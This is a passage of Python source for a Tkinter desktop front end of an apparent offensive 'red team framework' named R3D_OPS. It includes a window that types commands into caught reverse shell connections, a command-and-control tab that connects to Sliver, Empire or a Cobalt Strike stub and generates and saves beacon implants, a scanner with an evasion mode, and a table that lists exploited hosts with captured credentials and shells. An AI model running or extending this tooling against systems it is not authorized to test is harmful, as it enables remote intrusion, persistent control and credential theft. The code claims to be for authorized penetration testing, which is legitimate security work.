        self._safe_put(("log","[*] All listeners stopped"))

    def _listener_open_shell(self, _=None):
        sel = self._tv_lis.selection()
        if not sel:
            return
        lid   = int(self._tv_lis.item(sel[0])["values"][0])
        entry = self._lis_entries.get(lid, {})
        conns = entry.get("conns",[])
        if not conns:
            messagebox.showinfo("No shells",
                                "No connections on this listener yet")
            return
        conn, addr = conns[-1]
        self._open_shell_window(conn, addr)

    def _open_shell_window(self, conn: socket.socket, addr: tuple):
        win = tk.Toplevel(self.root)
        win.title(f"Shell — {addr[0]}:{addr[1]}")
        win.configure(bg=C["bg"])
        win.geometry("820x520")

        out = scrolledtext.ScrolledText(
            win, bg=C["bg"], fg=C["green"],
            font=FMS, state="disabled", relief="flat")
        out.pack(fill="both", expand=True, padx=6, pady=6)

        def _append(text: str):
            out.config(state="normal")
            out.insert("end", text)
            out.see("end")
            out.config(state="disabled")

        inp_frame = _f(win, bg=C["bg"])
        inp_frame.pack(fill="x", padx=6, pady=(0,4))
        inp = _e(inp_frame, width=600)
        inp.pack(side="left", fill="x", expand=True)

        def _send(_=None):
            cmd = inp.get().strip()
            if not cmd:
                return
            inp.delete(0,"end")
            _append(f"\n$ {cmd}\n")
            try:
                conn.sendall((cmd + "\n").encode())
            except Exception as exc:
                _append(f"[!] Send error: {exc}\n")

        inp.bind("<Return>", _send)
        _b(inp_frame, "Send", cmd=_send, w=8).pack(side="left", padx=4)
        inp.focus_set()

        def _recv():
            while True:
                try:
                    data = conn.recv(4096)
                    if not data:
                        break
                    win.after(0, lambda d=data:
                              _append(d.decode(errors="replace")))
                except Exception:
                    break
            win.after(0, lambda:
                      _append("\n[!] Connection closed\n"))

        threading.Thread(target=_recv, daemon=True).start()
        win.protocol("WM_DELETE_WINDOW",
                     lambda: (conn.close(), win.destroy()))

    # ── C2 TAB ─────────────────────────────────────────────────────────────
    def _build_c2_tab(self):
        f = _f(self._nb)
        self.tab_c2 = f
        _l(f, "COMMAND & CONTROL", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=6)
        _sep(f).pack(fill="x", padx=8)

        cr = _f(f); cr.pack(fill="x", padx=8, pady=6)
        _l(cr, "Framework:").pack(side="left")
        self._c2_fw = ttk.Combobox(
            cr, values=["sliver","empire","cobalt_strike_stub"],
            width=16)
        self._c2_fw.set("sliver")
        self._c2_fw.pack(side="left", padx=4)
        _l(cr, "URL:").pack(side="left")
        self._c2_url = _e(cr, width=220)
        self._c2_url.pack(side="left", padx=4)

        cr2 = _f(f); cr2.pack(fill="x", padx=8, pady=4)
        _l(cr2, "Token/Pass:").pack(side="left")
        self._c2_tok = _e(cr2, width=220, show="*")
        self._c2_tok.pack(side="left", padx=4)
        _b(cr2, "Connect",    cmd=self._c2_connect,
           w=10, color=C["green"]).pack(side="left", padx=4)
        _b(cr2, "Disconnect", cmd=self._c2_disconnect,
           w=12, color=C["red"]).pack(side="left", padx=4)

        self._c2_status = _l(f, "● Disconnected",
                              color=C["red"], font=FM)
        self._c2_status.pack(anchor="w", padx=10, pady=4)

        _sep(f).pack(fill="x", padx=8, pady=6)
        _l(f, "BEACON / IMPLANT", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=4)

        br = _f(f); br.pack(fill="x", padx=8, pady=4)
        _l(br, "LHOST:").pack(side="left")
        self._c2_lhost = _e(br, width=140)
        self._c2_lhost.pack(side="left", padx=4)
        _l(br, "LPORT:").pack(side="left")
        self._c2_lport = _e(br, width=60)
        self._c2_lport.insert(0,"443")
        self._c2_lport.pack(side="left", padx=4)
        _l(br, "OS:").pack(side="left")
        self._c2_os = ttk.Combobox(br,
                                   values=["linux","windows","macos"],
                                   width=8)
        self._c2_os.set("linux")
        self._c2_os.pack(side="left", padx=4)
        _b(br, "Generate & Save", cmd=self._c2_beacon,
           w=16, color=C["amber"]).pack(side="left", padx=6)

        _sep(f).pack(fill="x", padx=8, pady=6)
        _l(f, "ACTIVE SESSIONS", color=C["cyan"], font=FH).pack(
            anchor="w", padx=8, pady=4)
        cols = ("ID","Hostname","OS","User","Last Seen","Status")
        frm, self._tv_c2 = _stree(f, cols, h=6)
        frm.pack(fill="both", expand=True, padx=8, pady=4)
        for col, w in zip(cols,(60,160,80,120,160,80)):
            self._tv_c2.column(col, width=w)
        _b(f, "⟳ Refresh sessions",
           cmd=self._c2_refresh, w=18).pack(anchor="w", padx=8, pady=4)

    def _c2_connect(self):
        fw  = self._c2_fw.get()
        url = self._c2_url.get().strip()
        tok = self._c2_tok.get().strip()
        if not url or not tok:
            messagebox.showerror("Error","URL and token required"); return
        self.c2_client = C2Client(fw, {"url": url, "token": tok})

        def worker():
            ok = self.c2_client.connect()
            if ok:
                self._safe_put(("log", f"[+] C2 connected → {fw} @ {url}"))
                self._c2_status.config(text="● Connected", fg=C["green"])
            else:
                self._safe_put(("log", f"[!] C2 connection failed"))
                self._c2_status.config(text="● Error", fg=C["red"])
        threading.Thread(target=worker, daemon=True).start()

    def _c2_disconnect(self):
        self.c2_client = None
        self._c2_status.config(text="● Disconnected", fg=C["red"])
        self._safe_put(("log","[*] C2 disconnected"))

    def _c2_beacon(self):
        if not self.c2_client:
            messagebox.showerror("Error","Connect to a C2 first"); return
        lh = self._c2_lhost.get().strip()
        try:
            lp = int(self._c2_lport.get())
        except ValueError:
            messagebox.showerror("Error","Invalid port"); return
        if not lh:
            messagebox.showerror("Error","LHOST required"); return

        save = filedialog.asksaveasfilename(
            defaultextension=".bin",
            filetypes=[("Binary","*.*"),("EXE","*.exe")])
        if not save:
            return

        def worker():
            try:
                data = self.c2_client.generate_beacon(lh, lp)
                if data:
                    Path(save).write_bytes(data)
                    self._safe_put(("log",f"[+] Beacon saved → {save}"))
                else:
                    self._safe_put(("log",
                                    "[~] Beacon stub returned no data "
                                    "(requires live C2)"))
            except Exception as exc:
                self._safe_put(("log",f"[!] Beacon error: {exc}"))
        threading.Thread(target=worker, daemon=True).start()

    def _c2_refresh(self):
        self._tv_c2.delete(*self._tv_c2.get_children())
        if not self.c2_client:
            messagebox.showinfo("C2","Not connected"); return
        self._safe_put(("log",
                        "[*] Session refresh (implement per-framework API)"))

    # ── SCAN CONTROL ───────────────────────────────────────────────────────
    def _start_scan(self):
        target = self._target.get().strip()
        if not target:
            messagebox.showwarning("No target","Enter a target first")
            return
        if self._scan_thread and self._scan_thread.is_alive():
            messagebox.showinfo("Busy","A scan is already running")
            return

        cfg  = self.cfg_panel.get_config()
        self._apply_session(cfg)
        self._stop_evt.clear()
        self._findings = []
        self._tv_ports.delete(*self._tv_ports.get_children())
        self._tv_exploits.delete(*self._tv_exploits.get_children())

        self._btn_start.config(state="disabled")
        self._btn_stop.config(state="normal")
        self._progress.start(12)
        self.status_bar.set("Scanning…", C["amber"])
        self._safe_put(("log", f"[*] Starting scan → {target}"))
        self.plugin_manager.run_hook("pre_scan", target, cfg)

        def worker():
            try:
                scope = (be.ScopeGuard(cfg["scope"])
                         if cfg.get("scope") else None)
                supp  = (be.Suppressor(cfg["suppress"])
                         if cfg.get("suppress") else None)
                orch  = be.OrchestratorV10(
                    target, cfg,
                    scope=scope,
                    suppressor=supp)
                orch.run()
                kg = orch.kg

                for node in getattr(kg,"nodes",[]):
                    if node.get("type") == "port":
                        self._safe_put(("port_row", (
                            node.get("port",""),
                            node.get("state",""),
                            node.get("service",""),
                            node.get("version",""),
                            ",".join(node.get("cves",[])),
                            node.get("source",""),
                        )))

                findings = getattr(kg,"findings",[])
                self._findings = findings
                self.plugin_manager.run_hook("post_scan", target, findings)
                self._safe_put(("scan_done", findings))

                webhook = cfg.get("webhook","")
                if webhook:
                    be.notify(webhook, {
                        "target":   target,
                        "findings": len(findings),
                    })
            except Exception as exc:
                self._safe_put(("log", f"[!] Scan error: {exc}"))
                self._safe_put(("scan_err", str(exc)))

        self._scan_thread = threading.Thread(
            target=worker, daemon=True)
        self._scan_thread.start()

    def _stop_scan(self):
        self._stop_evt.set()
        for fn in (getattr(be,"cancel",None),
                   getattr(be,"request_stop",None),
                   getattr(be,"stop",None)):
            if callable(fn):
                try:
                    fn()
                except Exception:
                    pass
        self._scan_done_ui()
        self._safe_put(("log","[~] Scan stopped by user"))

    def _scan_done_ui(self):
        self._progress.stop()
        self._btn_start.config(state="normal")
        self._btn_stop.config(state="disabled")
        self.status_bar.set("Ready", C["dim"])

    # ── SESSION CONFIG ─────────────────────────────────────────────────────
    def _apply_session(self, cfg: Dict[str, Any]):
        try:
            be._RATE_LIMITER._min_interval = 1.0 / max(cfg.get("rps",2), 0.01)
        except AttributeError:
            pass
        if not cfg.get("verify_ssl", True):
            try: be.HTTP.set_verify_ssl(False)
            except AttributeError: pass
        proxy = cfg.get("proxy","")
        if proxy:
            try: be.HTTP.set_proxy(proxy)
            except AttributeError: pass
        ba = cfg.get("basic_auth","")
        if ba and ":" in ba:
            try:
                u, p = ba.split(":",1)
                be.HTTP.set_basic_auth(u, p)
            except AttributeError: pass
        tok = cfg.get("bearer","")
        if tok:
            try: be.HTTP.set_bearer_token(tok)
            except AttributeError: pass
        if cfg.get("debug_log"):
            try: be.HTTP.set_debug_logging(True)
            except AttributeError: pass
        wl = cfg.get("wordlist","")
        if wl:
            try: be.FuzzPlugin.load_wordlist(wl)
            except AttributeError: pass
        if HAS_EVASION:
            try:
                be.EVASION.mode     = cfg.get("evasion","stealth")
                be.EVASION._base_rps = cfg.get("rps",2)
            except AttributeError: pass
        # sync LHOST/LPORT to payload + C2 tabs
        lh = cfg.get("lhost","")
        lp = str(cfg.get("lport",4444))
        if hasattr(self,"tab_payload"):
            if lh:
                self.tab_payload._lhost.delete(0,"end")
                self.tab_payload._lhost.insert(0, lh)
            self.tab_payload._lport.delete(0,"end")
            self.tab_payload._lport.insert(0, lp)

    # ── QUEUE PUMP (runs on main thread) ───────────────────────────────────
    def _poll_queue(self):
        try:
            while True:
                msg = self._q.get_nowait()
                kind, *data = msg if isinstance(msg, tuple) else (msg,)
                self._handle_msg(kind, data)
        except queue.Empty:
            pass
        self.root.after(50, self._poll_queue)

    def _handle_msg(self, kind: str, data: list):
        if kind == "log":
            self.console.log(data[0])
        elif kind == "port_row":
            self._tv_ports.insert("","end", values=data[0])
        elif kind == "exploit_row":
            d = data[0]
            self._tv_exploits.insert("","end", values=(
                d.get("service",""),
                "✓ pwned" if d.get("success") else "✗ failed",
                str(d.get("credentials",[])),
                d.get("shell",""),
                d.get("output","")[:80],
                d.get("timestamp",""),
            ))
        elif kind == "scan_done":
            findings = data[0]
            self.tab_findings.load(findings)
            self._scan_done_ui()
            n = len(findings)
            crit = sum(1 for f in findings
                       if f.get("severity","").lower() == "critical")
            self.status_bar.set(
                f"Scan complete — {n} findings, {crit} critical",
                C["green"])
            self._stat_lbl.config(
                text=f"Findings: {n}  Critical: {crit}")
            self._safe_put(("log",
                            f"[+] Done — {n} findings "
                            f"({crit} critical)"))
            self._reports_load()
        elif kind == "scan_err":
            self._scan_done_ui()
            self.status_bar.set("Scan failed", C["red"])
        elif kind == "pe_out":
            self._pe_out.insert("end", data[0])
            self._pe_out.see("end")
        elif kind == "discover_row" and hasattr(self,"tab_discover"):
            self.tab_discover.add_row(data[0])

    def _safe_put(self, msg):
        self._q.put(msg)

    # ── MULTI-TARGET ───────────────────────────────────────────────────────
    def _open_multi_target(self):
        def on_targets(targets: List[str]):
            self._safe_put(("log",
                            f"[*] Multi-target: {len(targets)} targets"))
            for t in targets:
                self._target.delete(0,"end")
                self._target.insert(0, t)
                self._start_scan()
                self._scan_thread.join()
        MultiTargetManager(self.root, on_targets)

    # ── MENU ACTIONS ───────────────────────────────────────────────────────
    def _menu_save_session(self):
        path = filedialog.asksaveasfilename(
            defaultextension=".json",
            filetypes=[("JSON","*.json")])
        if path:
            cfg = self.cfg_panel.get_config()
            cfg["target"] = self._target.get().strip()
            Path(path).write_text(json.dumps(cfg, indent=2))

    def _menu_load_session(self):
        path = filedialog.askopenfilename(
            filetypes=[("JSON","*.json")])
        if not path:
            return
        try:
            cfg = json.loads(Path(path).read_text())
            for k, v in cfg.items():
                if k == "target":
                    self._target.delete(0,"end")
                    self._target.insert(0, v)
                elif k in self.cfg_panel._vars:
                    try:
                        self.cfg_panel._vars[k].set(v)
                    except Exception:
                        pass
        except Exception as exc:
            messagebox.showerror("Load session", str(exc))

    # ── MISC ───────────────────────────────────────────────────────────────
    def _caps_line(self):
        parts = []
        if getattr(be,"HAS_NMAP",False):    parts.append("nmap")
        if getattr(be,"HAS_PARAMIKO",False):parts.append("ssh")
        if getattr(be,"HAS_REQUESTS",False):parts.append("http")
        if getattr(be,"HAS_REDIS",False):   parts.append("redis")
        if HAS_SHODAN:                       parts.append("shodan")
        if HAS_EVASION:                      parts.append("evasion")
        self.status_bar.set_caps(
            "Capabilities: " + (", ".join(parts) if parts else "stub mode"))

    def _spawn(self, fn: Callable, *args):
        threading.Thread(target=fn, args=args, daemon=True).start()

    def _about(self):
        messagebox.showinfo(
            f"R3D_OPS v{self.VERSION}",
            "Senior Red Team Framework\n"
            "Desktop Interface — Advanced Plugin Edition\n\n"
            "For authorized penetration-testing engagements only.\n"
            "Use responsibly and in compliance with applicable law.")

    def _on_close(self):
        self.listener_mgr.stop_all()
        self.root.destroy()

    def run(self):
        self.root.mainloop()


# ╔══════════════════════════════════════════════════════════════════════════╗
# ║  ENTRY POINT                                                             ║
# ╚══════════════════════════════════════════════════════════════════════════╝

if __name__ == "__main__":
    app = R3DApp()
    app.run()
